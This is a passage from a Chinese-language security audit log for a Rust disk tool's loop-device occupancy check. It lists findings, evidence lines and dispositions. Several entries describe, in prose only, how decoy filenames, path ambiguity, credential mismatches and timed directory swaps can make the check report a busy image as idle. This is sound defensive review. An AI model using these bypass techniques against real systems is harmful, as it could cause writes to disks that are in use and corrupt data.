- 反方：最强反方：1770-1773 行的 `!why.contains("backing_file")` 断言名义上像是在守“不读 backing_file”，但它只检查错误字符串里有没有这个单词——变异 B 在调用 `observe_backing` 时若产生 I/O 错误且未拼接进 `why`，或者像本测试这样正常拼接 Unknown 文案而丢弃 obs 结果，文案里就不会出现 `backing_file`。因此不能仅凭测试名 `without_consulting_sysfs` 把这些断言当作“0 次 sysfs 调用”的机械证明；但它们在防“Status 错误被静默跳过”这一方向上仍然有效（`let Occupancy::Unknown ... else panic` 会抓住跳过返回 Idle 的回归）。
- 推翻条件：若在 1766-1774 或 1792-1795 行找到了对 `observe_backing` 闭包调用次数为 0 的计数断言或对 `LoopUnknownReason` 语义内容的精确匹配断言，则“本格只做文案/空格断言”的边界描述需修订（主审逐行核对该段未见此类断言）。
- 挂根：无
- 记录者：主审

### C-031 · boundary · active
- 所属格：S-016
- 陈述：本格（occupancy.rs:1896-1960）内可直接证明的保证 P 与测试边界：(1) 本格完整包含 `an_unopenable_loop_backing_symlink_is_never_followed_to_another_inode` 的全部断言（1897-1912 行）：末段符号链接路径调用 `observe_backing_path_identity(&link)` 返回 `UnopenableLoopBacking::IdentityUnresolved`（1898-1901 行），且同一回退链经 `image_occupancy_with`（注入 `NodeUnopenable`）返回 `Occupancy::Unknown` 而非 `Idle`（1902-1911 行）——这两项保证的断言都在本格行号内，且主审实测随 occupancy 测试组通过（42/42 exit 0）。(2) 本格 1934-1937 行断言非绝对相对路径 `relative-backing.img` 返回 `IdentityUnresolved`。(3) 边界终止处：本格内的 `backing_path_identity_opens_regular_file_and_rechecks_path_identity`（1916-1938 行）只正常调用一次普通文件并断言返回 `IdentityResolved{..., Replaceable}` 与非绝对路径拒绝，并未制造 open 与 lstat 之间的身份变化，故只证明“普通输入下函数能返回非平凡 `IdentityResolved`”（排除恒返回 `IdentityUnresolved` 的假实现），不能证明其函数名里的 `rechecks_path_identity`（C-008 变异 A 已实测删掉 lstat 比对仍全绿）。同理，1942-1960 行的 FIFO 测试在本格内只包含 `mkfifo` 与 writer 线程准备（1945-1960 行），其类型拒绝与非阻塞判定断言在 1968-1975 行（属于 S-017 格），不作本格 basis 证据。
- 证据：
  - read · src/platform/linux/occupancy.rs:1899 · 「observe_backing_path_identity(&link),」
  - read · src/platform/linux/occupancy.rs:1922 · 「observe_backing_path_identity(&file),」
  - read · src/platform/linux/occupancy.rs:1935 · 「observe_backing_path_identity(std::path::Path::new("relative-backing.img")),」
  - read · src/platform/linux/occupancy.rs:1947 · 「unsafe { libc::mkfifo(c_path.as_ptr(), 0o600) },」
  - run · `cargo test --offline --lib occupancy` · exit 0 · 实测 exit 0：42 passed; 0 failed，含 an_unopenable_loop_backing_symlink_is_never_followed_to_another_inode 与 backing_path_identity_opens_regular_file_and_rechecks_path_identity。
- 反方：最强反方：末段符号链接测试本身已经覆盖了“末段符号链接不穿透到目标 inode”的完整行为（有 `IdentityUnresolved` 与整链 `Unknown` 两层断言），把它单独拿出来作为本格核心保证是完全扎实的；边界主要在相邻的普通文件测试名过强（rechecks 名不副实）与 FIFO 测试跨格——把本格 basis 落在前两项完整闭合的断言上即可避免跨格与弱测试依赖。
- 推翻条件：若本格 1898-1901 或 1902-1911 行断言被删除或放宽为接受 `Occupancy::Idle`/`IdentityResolved`，则本结论中关于末段符号链接的保证不再由本格测试钉住。
- 挂根：无
- 记录者：主审

### C-032 · boundary · active
- 所属格：S-018
- 陈述：英文占用边界段第 35 行本提交新增回退句（`When a loop node can be opened...` 至 `...a matching identity binds the loop to this target.`）的契约边界核对：(1) 与代码一致的部分——节点可打开时非 `ENXIO` 的 `LOOP_GET_STATUS64` 失败立即 `Unknown` 且不查 sysfs（对应 occupancy.rs:696-704）；仅节点打不开才读 `loop/backing_file`（705-706 行）；可读空值证未绑定跳过（`observe_sysfs_backing` 503-504 行 `Unbound`）；属性不可读 `Unknown`；非空值须绝对路径且末段以 `O_NOFOLLOW` 打开（`observe_backing_path_identity` 514-520 行，`p.is_absolute()` 拒绝相对路径，注意文档这里准确写的是 `leaf` 末段符号链接，与代码只检查末段 symlink 一致）；身份取自句柄 `fstat`（523-529 行）。(2) 文档与实现的偏差/边界——其一，文档写“祖先目录 writable by this process per kernel `access(W_OK)` (covering ACLs)”，未交代 `access` 按 real uid/gid 判（C-002 的凭据错配通道），也未交代 `EROFS` 被当 `NotWritable`（C-028 的 ro 挂载链假不可替换通道）；其二，文档末句写“if an ancestor check fails or the leaf identity no longer matches... it yields `Unknown`. Only when every ancestor is verified non-writable... does a resolved identity different from the target rule out this loop; a matching identity binds the loop to this target.”——代码 `classify_unopenable_loop_backing`（loop_backing.rs:118）在 `(dev,ino)==target` 短路时无视 `replaceable` 为 `Replaceable` 或 `Unknown` 一律返回 `LoopFallback::Identity(target)`，在 `allow_dm=false` 下返回 `Used` 而非 `Unknown`；文档把“祖先检查失败/不可写即 `Unknown`”写在无条件 `it yields Unknown` 分句里，仅靠后一句“matching identity binds”隐含目标匹配优先，读者按前一分句会预期祖先权限查询失败时即使身份命中也返回 `Unknown`。其三，句柄身份来自路径重开 `fstat` 而非内核 loop backing 句柄（C-007 已证 `d_path` 字符串歧义可使命中路径 inode 偏离内核绑定 inode），且“binds the loop to this target”在 `allow_dm=true` 的 PV LVM 路径下还可能只走到 DM-only holders 豁免而非最终 `Used`（occupancy.rs:771-772）。此外本行基线继承的挂载命名空间遍历旧句失真另见同格 C-010。
- 证据：
  - read · docs/en/internals.md:33 · 「## Occupancy boundary」
  - read · docs/en/internals.md:35 · 「Only when the loop node itself cannot be opened」
  - read · docs/en/internals.md:35 · 「a matching identity binds the loop to this target」
  - read · docs/en/internals.md:35 · 「block device」
- 反方：最强反方：按英文自然语篇，段末 `a matching identity binds the loop to this target` 可以读作对前句例外条件的收尾补充（即目标匹配是更高优先级规则），且对正常单挂载 `rw` 文件系统上 `ruid==euid` 的非 root 读者，文档对大部分条件的概括方向成立。因此这里定为 `boundary`（精确界定文档承诺与代码短路顺序/凭据/EROFS/命名空间前提的边界落差），不另立一个独立高危文档 finding。
- 推翻条件：若 `classify_unopenable_loop_backing` 把 `(*dev,*ino)==target` 放在 `replaceable` 检查之后（祖先不可确认时返回 `Unknown` 而非 `Identity(target)`），或 `path_chain_manipulability` 改用 `AT_EACCESS` 且不映射 `EROFS` 为 `NotWritable`，则本结论对应分支的文档落差描述不再适用。
- 挂根：无
- 记录者：主审

### C-033 · boundary · active
- 所属格：S-024
- 陈述：保证边界（执行前 `reprobe` 重探链的信任前提，preflight.rs:1549-1590）：`reprobe` 由 `verify_occupancy` 在 preflight.rs:1177 调用，把计划记录的 `snapshot.scope` 重探结果交 1180-1205 行判定（`Unknown` 在 1182-1186 行拒绝）。在 `reprobe` 内部：`OccupancyScope::Target` 调 `occupancy_attached_to` 并传 `OccupancyRequest::Target`（1557-1561 行，`allow_dm=false`）；`TargetLvm` 传 `OccupancyRequest::Lvm`（1562-1564 行，`allow_dm=true`）；`TargetThenPartition { number }` 先以 `OccupancyRequest::Lvm` 探测整镜像 `base`（1566-1570 行），随后用 `if !UsageReading::of(&base).admits() { return Ok(base); }`（1571-1573 行）判整镜像是否放行——只有 `base` 为 `Idle` 才继续 `verify_target_path_binding` 并打开分区设备探测其 `OccupancyRequest::Target` 占用（1574-1587 行）。边界终止处：`UsageReading::of(&base).admits()` 只对 `Unknown` 或真实 `Used` 返回 false；若上游回退对整镜像错误地产出 `Occupancy::Idle`，`reprobe` 会把它当成明确空闲继续往下走（或在 `TargetLvm` 直接交回 `Idle`），重验层本身不校验 `Idle` 的来源可信度。
- 证据：
  - read · src/app/execute/preflight.rs:1557 · 「platform.occupancy_attached_to(」
  - read · src/app/execute/preflight.rs:1571 · 「if !UsageReading::of(&base).admits() {」
- 反方：最强反方：`reprobe` 对 `Occupancy::Unknown` 的传递是诚实的（`admits()` 对 `Unknown` 为 false，原样 `return Ok(base)` 交 `verify_occupancy` 1182-1186 拒绝），其按 LVM scope 使用 `OccupancyRequest::Lvm` 也与计划语义一致——它不是引入错误的源头，缺陷在于把回退假 `Idle` 视作可信重探输入。
- 推翻条件：若 `TargetThenPartition` 分支在 `base` 为 `Unknown` 时不提前返回而是继续探测分区并返回分区 `Idle`（忽略整镜像 Unknown），则“`Unknown` 不被 `reprobe` 折叠”的边界判断被推翻（主审读 1571-1573 行确认 `return Ok(base)` 原样返回 Unknown）。
- 挂根：无
- 记录者：主审

### C-034 · boundary · active
- 所属格：S-025
- 陈述：保证边界（镜像 PV resize 选择 `occupancy_for_lvm` 的输入域，`src/app/observe/resize.rs:190-205`）：`is_pv` 仅在 `selected` 为 `Some(partition)` 且 `partition.content == ContentKind::Lvm2Pv` 时为真（190-192 行 `selected.as_ref().is_some_and(...)`，未选中分区时恒 false）；`occupancy` 初始值为 `platform.occupancy(&target.path)`（172 行，普通 `allow_dm=false`），只在 `is_pv && !target.kind.is_block_device()` 时才改用 `platform.occupancy_for_lvm(&target.path)?`（194-198 行，`allow_dm=true`），注释 193 行明示意图为“PV 镜像的 loop 被 dm 栈持有时仍可收尾”。因此 `occupancy_for_lvm` 的消费入口限于“镜像 PV 且选中了 LVM2_PV 类型分区”的 resize 场景，不会无条件放宽普通镜像写表或普通文件系统 resize；而在该窄场景内，回退得到的假 `Idle` 或上游 `LoopFallback::Identity` 命中目标后触发的 DM-only holders 豁免（occupancy.rs:756-772，仅当 holders 完整、非空且名称全以 `dm-` 开头才 `Ok(true)` 跳过）会把占用结果直接变成 `Idle`。
- 证据：
  - read · src/app/observe/resize.rs:190 · 「let is_pv = selected」
  - read · src/app/observe/resize.rs:195 · 「platform.occupancy_for_lvm(&target.path)?」
- 反方：最强反方：对“PV 被 DM 栈持有即可在线扩展”的既有设计来说，`allow_dm=true` 是授权行为而非缺陷；只有当 C-002/C-007/C-028 使本不该排除的 loop 产生 `Identity(非目标)` 或 `Unbound` 时，这里的 PV 分支才会把一个真实非 DM 占用漏成 `Idle`。非 PV 镜像不会走到 195 行。
- 推翻条件：若 `is_pv` 计算不再要求 `ContentKind::Lvm2Pv`（或 194 行条件去掉 `!target.kind.is_block_device()` 导致块设备 PV 也走镜像 `occupancy_for_lvm`），则本结论的窄输入域边界被推翻。
- 挂根：无
- 记录者：主审

### C-035 · negative · active
- 所属格：S-026
- 陈述：保证 P：resize 计划写入占用快照 `OccupancyScope` 时（`src/app/decide/command/resize/mod.rs:482-505`），选 `TargetLvm` 的谓词 `is_pv && !snapshot.target.kind.is_block_device()`（487-490 行）与计划观察层 `resize.rs:194` 决定是否调用 `occupancy_for_lvm` 的谓词逐项一致，其余形态统一记 `OccupancyScope::Target`（491 行），不会出现计划时按普通占用判定、执行前重验却按 LVM 豁免重探（或反向错配）的范围错位。此外当 `steps` 含 `StepKind::WriteTable`（`writes_table`）时，`extra_partitions` 从 `table_partitions` 取全集，且若 `table_partitions` 为 `Probe::Unknown` 则直接返回 `Err(Refusal::OccupancyUnknown {...})`（500-503 行），不把未知分区全集当成空列表。
- 证据：
  - read · src/app/decide/command/resize/mod.rs:489 · 「OccupancyScope::TargetLvm」
  - read · src/app/decide/command/resize/mod.rs:494 · 「let writes_table = steps」
  - read · src/app/decide/command/resize/mod.rs:502 · 「return Err(Refusal::OccupancyUnknown {」
- 反方：最强反方：谓词一致只保证“两次都用同一把尺子量”；若这把尺子在 PV 分支里因回退给出了假 `Idle`，计划快照 `snapshot.occupancy` 与执行前 `verify_occupancy` 重探得到的 `observed` 会同为 `Idle` 并通过 `observed != snapshot.occupancy` 相等检查（preflight.rs:1199）——一致性契约无法弥补上游假空闲。
- 推翻条件：若 `occupancy_snapshot` 对 `is_pv && !is_block_device` 返回 `OccupancyScope::Target`（或把非 PV 返回 `TargetLvm`），或在 `writes_table` 且 `table_partitions` 为 `Probe::Unknown` 时返回 `Ok` 继续构造快照，则本结论被推翻。
- 挂根：无
- 记录者：主审

### C-036 · boundary · active
- 所属格：S-027
- 陈述：保证 P 与跨层托付边界（`src/app/decide/admission/usage.rs:190-260`）：`admit_whole_occupancy` 只对 `UsageReading::Idle` 返回 `None`（放行），对 `Occupied`、`MultiDeviceMember` 与 `Unknown` 全部返回 `Some(UsageBlock)`（193-200 行，注释 190 行“Used、多设备 btrfs 成员与 Unknown 都拒绝”与实现一致）；`admit_table_partition_usage_set` 对分区集合 `Probe::Unknown` 返回 `Err(UsageBlock::Unknown(...))`（219-225 行），注释 214-215 行承诺“集合本身 Unknown 时不返回空切片”成立。跨层边界终止处：`admit_partition_usage` 对 `PartitionUsageFacts::ImageContent` 分支只调用 `admit_partition_occupancy(*number, occupancy)`（256-258 行），不检查挂载与 swap；这与 `snapshot.rs:170-171`“镜像分区挂载/swap 必先绑 loop，由整镜像占用判定覆盖”的托付相配套——意味着镜像分区挂载/swap 占用在准入层的唯一防线是整目标占用结果。一旦回退把整目标占用错报为 `Idle`，`admit_whole_occupancy` 在 193 行返回 `None`，分区级 `ImageContent` 检查也不会补查 loop 绑定或挂载，整目标假 `Idle` 会直接转化为整盘与分区两层的放行结论（前提：内容占用探测本身未另报占用/Unknown）。
- 证据：
  - read · src/app/decide/admission/usage.rs:193 · 「UsageReading::Idle => None,」
  - read · src/app/decide/admission/usage.rs:221 · 「Probe::Unknown { why } => {」
  - read · src/app/decide/admission/usage.rs:256 · 「PartitionUsageFacts::ImageContent {」
- 反方：最强反方：镜像内分区在宿主上确实没有独立的块设备节点挂载点或 swap 源（其使用必以宿主 loop 绑定为载体），所以“镜像只核内容占用”在回退可信时是自洽设计而非冗余缺失；`ImageContent` 不是设计错误的源头，但它把失败关闭完全押在整目标回退的 `Idle` 真实性上，使 C-002/C-007/C-028 的假 `Idle` 在分区层没有任何兜底。
- 推翻条件：若 `admit_partition_usage` 的 `ImageContent` 分支改为同时检查 `mount`/`swap_active` 字段（说明该变体已带独立挂载事实），或 `admit_whole_occupancy` 对 `UsageReading::Unknown` 返回 `None`，则本结论不成立。
- 挂根：无
- 记录者：主审

### C-037 · negative · active
- 所属格：S-028
- 陈述：保证 P：undo 判定层回写路径在 `src/app/decide/admission/undo.rs:225-255` 对已接收的占用输入失败关闭——对 `admit_whole_occupancy("recovering this target", occupancy)` 返回的任意 `Some(refusal)`（含 `UsageBlock::Unknown`）都转成 `Decision::Refuse` 并返回（237-241 行）；当回写目标带可恢复表原像且 `partition_usage` 为 `Probe::Unknown` 时也显式 `return Decision::Refuse(Refusal::OccupancyUnknown {...})`（242-250 行），表原像存在后像缺失（`postimage().is_none()`）同样返回 `RecoveryRefused`（231-233 行）。因此在 `Unknown` 输入下 undo 不会放行写回。边界：该保证以传入的 `occupancy` 快照本身真实为前提——`undo.rs:237` 使用 `admit_whole_occupancy`，若上游回退已在 `capture_recover` 把整目标占用写成假 `Idle`，237 行会得到 `None` 而不触发本拒绝（执行期另有 `verify_occupancy` 重探，但同样依赖回退输出）。
- 证据：
  - read · src/app/decide/admission/undo.rs:231 · 「return Decision::Refuse(Refusal::RecoveryRefused {」
  - read · src/app/decide/admission/undo.rs:237 · 「if let Some(refusal) = admit_whole_occupancy("recovering this target", occupancy)」
  - read · src/app/decide/admission/undo.rs:245 · 「return Decision::Refuse(Refusal::OccupancyUnknown {」
- 反方：最强反方：注释 235-236 行把“状态未知时保守拒绝”写得很明确，而代码对 `Some(Unknown)` 确实拒绝；冷读审查或读者若只看注释会以为 undo 万无一失，但本负向保证只能覆盖“给 Unknown 时拒绝”这一半，覆盖不了“把被占用现场错误地产出 Idle”的上游回退缺陷。
- 推翻条件：若 237-241 行的 `if let Some(refusal)` 改为仅匹配 `UsageBlock::Occupied`（忽略 `UsageBlock::Unknown`）或在 `Probe::Unknown` 分支不返回 `Decision::Refuse`，则本 negative 被推翻。
- 挂根：无
- 记录者：主审

### C-038 · boundary · active
- 所属格：S-029
- 陈述：边界界定（恢复命令现场快照 `capture_recover` 的占用采集方式，`src/app/observe/snapshot.rs:432-449`）：函数先 `open_target` 打开目标（437 行）并读取记录状态（439 行），随后在 440 行通过按路径入口 `platform.occupancy(&target.path)?` 采集 `occupancy` 存入 `RecoverSnapshot.occupancy`（445 行），并在 441 行调用 `partition_facts(platform, target)` 采集分区使用事实。边界：这里调用的是按路径 `occupancy`（`LinuxPlatform::occupancy` 中普通文件走 `OccupancySource::Path` 与 `(object.device, object.inode)`），不是基于已打开句柄的 `occupancy_attached_to`；该快照结果直接供 `records show` 展示与 undo/replay 判定层 `admit_whole_occupancy` 消费（undo.rs:237）。因此上游回退若在路径探测中返回假 `Idle`，`RecoverSnapshot` 在快照采集阶段就已经把已绑定 loop 的占用事实丢掉了——后面判定层即使严格拒绝 `Unknown` 也拿不到 `Unknown`；只能依赖执行阶段 `verify_occupancy` 用句柄重探（若重探回退同样给假 `Idle` 则也无法补救）。
- 证据：
  - read · src/app/observe/snapshot.rs:437 · 「let target = open_target(platform, request)?;」
  - read · src/app/observe/snapshot.rs:440 · 「let occupancy = platform.occupancy(&target.path)?;」
  - read · src/app/observe/snapshot.rs:441 · 「let (target, partition_usage) = partition_facts(platform, target);」
- 反方：最强反方：`capture_recover` 之后执行器在真正写回前还会跑 `verify_occupancy`（preflight.rs:1157 起）重新探测，并非拿一次旧快照就直接写盘；这比“快照一次终身有效”要稳健。但重探与初探调用的是同一个底层 loop 回退逻辑，若缺陷是确定性输入错配（如 C-007 的路径身份错配或 C-028 的 ro 链误分类）而非偶发竞态，重探同样会给出相同的假 `Idle` 并通过 `observed == snapshot.occupancy` 比较。
- 推翻条件：若 440 行改为 `platform.occupancy_attached_to(...)` 句柄探测（消除目标侧路径重开）或删除快照占用检查而完全依赖另一独立数据源，则本边界描述需相应修订。
- 挂根：无
- 记录者：主审

### C-039 · boundary · active
- 所属格：S-030
- 陈述：边界界定（镜像分区使用事实 `capture_partition_content` 的职责终止处，`src/app/observe/snapshot.rs:168-186`）：本格注释 170-171 行明确声明“镜像里的分区要被挂载或作为 swap 使用，必须先把镜像绑成 loop；整镜像的占用判定覆盖了这条路径，所以这里不产生挂载与 swap 事实”；代码（172-185 行）与注释一致——只通过 `platform.content_occupancy_at(image, offset)` 取内容占用并用 `Probe::from_result(..., "the partition content usage")` 包装为 `PartitionUsageFacts::ImageContent { number, offset, occupancy }`（178-185 行），不填造挂载或 swap 事实。边界：当底层内容探测报错时经 `Probe::from_result` 形成 `Probe::Unknown`（在分区准入侧按 Unknown 拒绝，非本函数把错误吞成 `Idle`）；但按设计这里没有第二套独立的 loop 枚举兜底——整镜像 loop 回退一旦漏掉已绑定 loop 并报 `Idle`，镜像分区的挂载/swap 占用证据就在本层与上游一起缺失。
- 证据：
  - read · src/app/observe/snapshot.rs:172 · 「pub fn capture_partition_content<P: OccupancyProbe + ?Sized>(」
  - read · src/app/observe/snapshot.rs:179 · 「platform.content_occupancy_at(image, offset),」
  - read · src/app/observe/snapshot.rs:182 · 「PartitionUsageFacts::ImageContent {」
- 反方：最强反方：要求 `capture_partition_content` 自己去枚举 loop 会违背项目“One authority per fact”和避免重复探测的原则——它已经显式声明由整镜像占用判定统一负责 loop 覆盖；本结论只是把这个跨模块托付的安全后果写实，不把它判为独立代码缺陷。
- 推翻条件：若 178-185 行把 `Probe::from_result` 的错误分支改成了 `Probe::Known(Occupancy::Idle)` 或给 `ImageContent` 填入了硬编码“未挂载”的宿主分区事实，则“不产生挂载/swap 事实且错误不被折叠”的边界陈述不成立。
- 挂根：无
- 记录者：主审

### C-040 · boundary · active
- 所属格：S-022
- 陈述：根形态传播半径（跨层消费者统一契约边界）：全仓离线写命令与恢复/现场采集对镜像整目标占用的采集汇聚到同一个生产入口 `platform.occupancy`——`new.rs:158`（`new` 建表）、`edit.rs:100`（`add`/`delete`/`set` 等表编辑）、`filesystem.rs:83,195`（文件系统/mkfs 离线快照）、`resize.rs:172,436`（resize 常规与在线快照）、`snapshot.rs:412,440`（记录现场与恢复现场）均为同一行形态 `let occupancy = platform.occupancy(&target.path)?;`；下游消费同样共用单一归一点 `UsageReading::of`（`usage.rs:192` 的 `admit_whole_occupancy`、内联收缩前置 `filesystem/resize.rs:100` 的 `UsageReading::of` 以及写前重验 `preflight.rs:1180`），该归一点只对 `Idle` 放行。因此回退假 `Idle` 的根形态不是分散在十几个互不相干的命令实现里，而是单点产生、多点同构放大：任何触发 C-002/C-007/C-028 且使回退返回 `Idle` 的现场，都会在这些写入口被同一张 `UsageReading` 判据当作空闲放行。边界终止处：在线块设备路径与块设备 `block_occupancy_from_source` 分支不经本镜像回退；`content_occupancy_at`/`btrfs_occupancy_from_source` 等分区/内容探测有各自的 btrfs/挂载判据，但对纯 loop 文件绑定本身的唯一系统枚举点仍是这条回退链。
- 证据：
  - read · src/app/observe/new.rs:158 · 「let occupancy = platform.occupancy(&target.path)?;」
  - read · src/app/observe/edit.rs:100 · 「let occupancy = platform.occupancy(&target.path)?;」
  - read · src/app/observe/filesystem.rs:83 · 「let occupancy = platform.occupancy(&target.path)?;」
  - read · src/app/observe/filesystem.rs:195 · 「let occupancy = platform.occupancy(&target.path)?;」
  - read · src/app/observe/resize.rs:172 · 「let occupancy = platform.occupancy(&target.path)?;」
  - read · src/app/observe/resize.rs:436 · 「let occupancy = platform.occupancy(&target.path)?;」
  - read · src/app/observe/snapshot.rs:412 · 「let occupancy = platform.occupancy(&target.path)?;」
  - read · src/app/execute/filesystem/resize.rs:100 · 「match UsageReading::of(&occupancy) {」
  - read · src/app/decide/admission/usage.rs:192 · 「match UsageReading::of(occupancy) {」
- 反方：最强反方：多个命令还各自有表完整性门禁、签名站点检查、记录锁或在线前置条件（例如在线收缩另有 `verify_online` 核对挂载身份，写表另有表快照比较），这些附加门禁能挡住它们各自针对的其他错误类型，但不能替代 loop 占用检查——它们大多数本身并不重新枚举 loop backing 身份，所以面对“仅 loop 占用被漏报为 Idle”的纯回退缺陷无法补位。
- 推翻条件：若在这些观察/执行入口中找到一条独立实现镜像 loop 反查、且不经过 `LinuxPlatform::occupancy`/`occupancy_attached_to` 的镜像回退路径（并能识别被回退漏掉的 loop 绑定），则“单点产生、无第二枚举兜底”的传播半径描述需收窄。
- 挂根：无
- 记录者：主审

### 候选线索处置
- CD-001 · merged · 来源：独立路 R1 · 线索：R1 F1：backing.trim_end_matches('\n') 剥掉文件名自身尾部换行，指向同目录前缀名诱饵 inode 并在 NonReplaceable 下返回 Idle。 · 回指结论：C-007 · 处置理由：主审安全断言测试独立重放确认（Stage 0 退出码 101 RED），作为 M1 并入路径重开身份 finding。
- CD-002 · finding · 来源：独立路 R1 · 线索：R1 F2：d_path 的 ' (deleted)' 后缀与字面同名诱饵文件歧义，unlink 后 inode 仍被 loop 绑定却被误判无关。 · 回指结论：C-007 · 处置理由：M2 字面 (deleted) 诱饵机制主审独立复跑确认（含本机 5.15 d_path readlink 实证与 Path/File 两种源 Idle），归入同一非目标跳过根因 finding。
- CD-003 · merged · 来源：独立路 R1 · 线索：R1 F3：d_path 按读者 current->fs->root 回溯，跨挂载命名空间/chroot/detached 返回码 1/2 被 d_path 吞掉而保留部分路径，读者重开落到诱饵；中间符号链接穿透。 · 回指结论：C-007 · 处置理由：作为 M3 并入：内核侧 v6.12 源码证据与用户态半段实测分开标注，5.15 真实 loop sysfs 原始字节缺口另由 R1 L1 deferred 承接。
- CD-004 · merged · 来源：独立路 R1 · 线索：R1 F4：同命名空间覆盖挂载/bind 栈顶遮蔽下 __prepend_path 沿原 mnt_mountpoint 拼字符串，而 open/lstat 穿过覆盖挂载落诱饵。 · 回指结论：C-007 · 处置理由：作为 M3 的覆盖挂载子场景并入：静态 __prepend_path 回溯与覆盖挂载路径查找语义、用户态半段 Idle 对照均记录。
- CD-005 · deferred · 来源：独立路 R1 待核线索 L1 · 线索：5.15.120 真实 loop 在尾部换行文件名、unlink backing、跨 mnt ns/chroot/MNT_DETACH 下 sysfs backing_file 原始字节未动态读取确认（内核侧依据为 v6.12 源码与普通文件 /proc/self/fd d_path 实测）。 · 处置理由：尚缺在具备挂载能力且受控隔离的 VM 中读取 5.15/目标内核真实 loop 在 img\n、unlink、跨 mnt ns、chroot、MNT_DETACH、bind 覆盖挂载下 `/sys/.../backing_file` 原始字节并与 LOOP_GET_STATUS64 身份对照；不影响已独立成立的 M1/M2，但决定 M3 内核半段证据等级。 · 回指目标：G-001
- CD-006 · dropped · 来源：独立路 R1 待核线索 L2 · 线索：上游 loop.c 中 loop_configure/loop_change_fd 写 lo->lo_backing_file 未见持 lo_lock 而 sysfs show 持 lo_lock 读，是否存在内核侧指针读撕裂窗口。 · 处置理由：主审回源 linux-loop.c 复核锁域与生命周期后维持 dropped（回应冷读指出的锁域细节）：事实核实——sysfs show（690-693 行）持 `lo_lock` 读 `lo->lo_backing_file` 并在锁内调 `file_path` 写入调用方缓冲 `buf`（故 693 行解锁后的 strlen/memmove 读的是 buf 内副本而非内核指针）；写者 `loop_change_fd`（597 行持 `lo_mutex`/global lock，625 行写 `lo_backing_file`，647 行解锁后 `fput(old_file)`）与 `loop_configure`（1090 行写指针早于 1099 `loop_sysfs_init` 与 1107 `lo_state=Lo_bound`）确实不持 `lo_lock`（仅 `__loop_clr_fd` 1144-1147 行持 `lo_lock` 清指针），存在锁域不一致的代码观察。不另立 finding 的理由：触发竞争需要另一主体对 loop 设备持有打开 fd 并执行特权 ioctl `LOOP_CHANGE_FD`（且要求 loop 已绑定且 `LO_FLAGS_READ_ONLY`，604-607 行），具备该能力的主体本就可随时通过 `LOOP_SET_FD`/`LOOP_CONFIGURE` 重映射 loop 承载，属于回退已声明不防的“外部特权主体并发改变映射/检查后变化”前提；对于回退的目标读者（自身打不开 loop 节点的非 root 用户）无法自行触发 `LOOP_CHANGE_FD`。这也不改变 C-007 静态 `d_path` 字符串歧义结论（M1/M2 无并发即成立）。
- CD-007 · merged · 来源：独立路 R1 待核线索 L3 · 线索：非跨命名空间下中间符号链接或第三方目录属主替换路径在 NonReplaceable 模型中的独立威胁归属。 · 回指结论：C-007 · 处置理由：非跨命名空间第三方目录属主换名已由主审确定性 FIFO 栅栏实验（M4）独立坐实；纯中间 symlink 穿透在 M3 用户态半段记录，归属问题在该 finding 中写明反方。
- CD-008 · merged · 来源：独立路 R2 · 线索：R2 F-1：非 root euid 持有效 CAP_DAC_OVERRIDE 时 access(W_OK) 清有效能力返回 EACCES 而实际 rename 成功。 · 回指结论：C-002 · 处置理由：与主审 C-002 的 CAP_DAC_OVERRIDE 机制相同；主审已在真实 image_occupancy_source 链路上做端到端竞争与 AT_EACCESS 归零对照。
- CD-009 · merged · 来源：独立路 R2 · 线索：R2 F-2：rgid != egid 无补充组时 access(W_OK) 按 real gid 判不可写而 rename 按 fsgid=egid 成功。 · 回指结论：C-002 · 处置理由：与主审 C-002 的 rgid!=egid 有效组机制相同（主审 C 实验 access=-1 EACCES 同时 rename=0 且端到端假 Idle 对照完成）。
- CD-010 · merged · 来源：独立路 R2 · 线索：R2 F-3：NonReplaceable 只约束当前 euid，第三方目录属主在 sysfs 读取与路径 open 之间换目录项，导致非目标假 Identity 跳过 loop。 · 回指结论：C-007 · 处置理由：R2 静态推断已由主审升级为确定性 FIFO 双进程栅栏实测（after_barrier_exchange=Idle、AT_EACCESS 单独修仍 Idle、取消非目标跳过转 Unknown），作为 M4 并入。
- CD-011 · merged · 来源：独立路 R2 · 线索：R2 F-4：internals.md:35 声称 loop 匹配时遍历命名空间查挂载及查块栈持有，image_occupancy_source 无 mountinfo 且 allow_dm=false 直接 Used。 · 回指结论：C-010 · 处置理由：主审核对两处文档原文与基线逐字一致、代码无 mountinfo 路径；allow_dm=false 下被 Used 兜底不改变放行，以 boundary 记录基线继承的描述失真与契约角色边界，不单列本 diff 功能 finding。
- CD-012 · finding · 来源：独立路 R2 · 线索：R2 F-5：测试门禁缺口——lstat dev/ino 复查变异、Status 分支读取 sysfs 丢弃结果变异预期存活；NonReplaceable 真实链无测试覆盖及若干弱断言/超范围测试名。 · 回指结论：C-008 · 处置理由：两个核心变异体由主审实跑确认 42/42 全绿存活（C-008）；F-5 次要弱断言与真实 NonReplaceable 链覆盖缺失一并写入 C-008 证据范围。

## 未关闭根（open / draft / refuted）
（无）

## 已关闭根（closed）
（无）

## 复发与升级
（无复发声明）
历史探针：未触发（无根/结构结论，无复发声明）
- 未挂根 finding 共 4 条，其中声明同形回扫未完成 0 条（按 root_gap_info 类别统计）；未触发历史探针不代表无需同形回扫

## 未判与人裁
（无）

## 范围外
- 与本 diff 无关的 GPT 编解码细节、LVM PV 收尾链内部步骤与 QEMU guest 协议实现 — 精确基线 diff 未修改这些实现；全量默认测试已运行覆盖其既有回归。仅在与回退占用结论消费相交处核对 UsageReading/preflight。

## 复核与回扫
- 一手回源结论名单（共 40 条）：C-001、C-002、C-003、C-004、C-005、C-006、C-007、C-008、C-009、C-010、C-011、C-012、C-013、C-014、C-015、C-016、C-017、C-018、C-019、C-020、C-021、C-022、C-023、C-024、C-025、C-026、C-027、C-028、C-029、C-030、C-031、C-032、C-033、C-034、C-035、C-036、C-037、C-038、C-039、C-040
### RV-001 · source_recheck · 主审
- 目标回指：C-001、C-002、C-003、C-004、C-005、C-006
- 复核摘要：主审逐条打开 C-001～C-006 所引源码与内核快照位置，核对行号、条件方向、测试命令退出码与自包含复现结果一致；其中 C-002 的复现脚本另从干净副本完整重放通过。
### RV-002 · falsification · 独立证伪复核代理（独立上下文，标签 falsify-1）+ 主审逐条回源裁决
- 目标回指：C-002、C-007、C-008、C-003、C-009
